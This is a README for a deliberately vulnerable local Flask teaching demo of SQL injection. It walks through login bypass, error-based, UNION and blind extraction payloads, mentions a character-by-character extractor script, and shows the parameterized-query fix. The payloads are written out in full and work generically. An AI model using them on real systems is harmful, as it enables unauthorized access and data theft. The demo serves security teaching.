# Demo 05 — SQL injection

> **Intentionally vulnerable.** Local demo only. The app concatenates request
> data into SQL strings; never do this in real code.

Shows two SQL injection bugs in one Flask app:

- **POST `/login`** — a login form where the query is built by concatenation.
  Database errors are rendered on the page (error-based SQLi).
- **GET `/search`** — the query is also concatenated, but the page only returns
  the number of matches. No rows are shown, so the data must be extracted one
  boolean at a time (blind SQLi).

Every SQL statement is printed to the app log, so students can see the exact
query that reaches SQLite:

```text
[SQL] SELECT id, username, role FROM users WHERE username = 'alice' AND password = 'wonderland'
[SQL] SELECT COUNT(*) AS n FROM secrets WHERE value LIKE '%flag%'
```

## Quick start

```bash
make up
make normal
make bypass
make logs
```

Open <http://127.0.0.1:8085/>.

The login form uses `type="text"` for the password field so the payload stays
visible during the demo.

## Demo script

### 1. Normal behaviour

Open `/login` and use `alice` / `wonderland`, or:

```bash
make normal
```

The page shows the query, the matching row, and `Logged in as alice — role: user`.

### 2. Authentication bypass

Username:

```text
' OR 1=1 -- 
```

Password: anything. Or:

```bash
make bypass
```

Result: `Logged in as admin — role: admin`.

The trailing space after `--` matters: it starts an SQL comment that hides the
rest of the original query (including the password check).

### 3. Visible database error

Username: `'` (a single quote), or:

```bash
make error
make error-table
```

The page shows the raw SQLite error, e.g.:

```text
Database error: OperationalError: unrecognized token: "x'"
```

This is the feedback an attacker uses for error-based injection. A more
explicit example is:

```text
' AND (SELECT 1 FROM nope) -- 
```

which produces `no such table: nope`. Run it with `make error-table`.

### 4. UNION-based extraction

Username:

```text
' UNION SELECT id, username, password FROM users -- 
```

or:

```bash
make union
```

The original query returns `id, username, role`. The injected `UNION` returns
`id, username, password`, so the password appears in the **role** column:

```text
Logged in as admin — role: S3cr3t-Adm1n-P@ss
```

### 5. Blind injection over GET

Open `/search?q=flag` — the page says `Found 1 match(es)` but does not show the
secret. Now compare a true and a false condition:

```bash
make blind-true     # q=' OR 1=1 -- 
make blind-false    # q=' AND 1=2 -- 
```

`blind-true` returns `Found 1 match(es)`; `blind-false` returns
`Found 0 match(es)`. The response body is the only signal — that is the
definition of blind SQL injection.

### 6. Extract the hidden secret

The `secrets` table contains `flag{bl1nd_sqli_ftw}`. The extractor asks one
yes/no question per character (the `AND` keeps the original `LIKE` filter, so
the condition controls the result):

```text
' AND (SELECT substr(value,1,1) FROM secrets WHERE name='flag')='f' -- 
```

Run it:

```bash
make blind-extract
```

Output:

```text
[+]  1: f  (f)
[+]  2: l  (fl)
...
[+] extracted: flag{bl1nd_sqli_ftw}
```

The script is `extract.py` (host-side, standard library only). It uses the
presence of `Found 1 match` in the response as the oracle.

### 7. Watch the queries

```bash
make logs       # follow the Flask app + [SQL] lines
make sql        # show the last SQL queries only
```

Read the query out loud after each payload — the injection is easiest to
understand when the resulting string is visible.

## The fix

Use **parameterized queries** and never concatenate request data:

```python
sql = "SELECT id, username, role FROM users WHERE username = ? AND password = ?"
rows = conn.execute(sql, (username, password)).fetchall()

sql = "SELECT COUNT(*) FROM secrets WHERE value LIKE ?"
rows = conn.execute(sql, (f"%{q}%",)).fetchall()
```

The database parses the query first; the parameters are sent separately and can
never change the SQL structure. Note that storing passwords in plaintext (as
this demo does) is also wrong — see Lecture 3 for `password_hash()` / bcrypt.

## Reset / cleanup

```bash
make reset      # recreate the container (fresh database)
make down
```

The SQLite file lives in `/tmp` inside the container; `make down` removes it.

## Files

- `compose.yaml` — Flask service, port 8085
- `Dockerfile` — `python:3.12-slim` + Flask
- `app.py` — the vulnerable endpoints and the SQL logger
- `schema.sql` — users + secrets, seeded at startup
- `templates/` — index, login, search
- `extract.py` — blind SQLi extractor (runs on the host)
- `Makefile` — build/run + one target per payload

## Safety

- Bound to `127.0.0.1` only.
- No host mounts, no Docker socket, no `--privileged`.
- The demo database is disposable and recreated on every start.
- Do not expose this container on a classroom or public network.
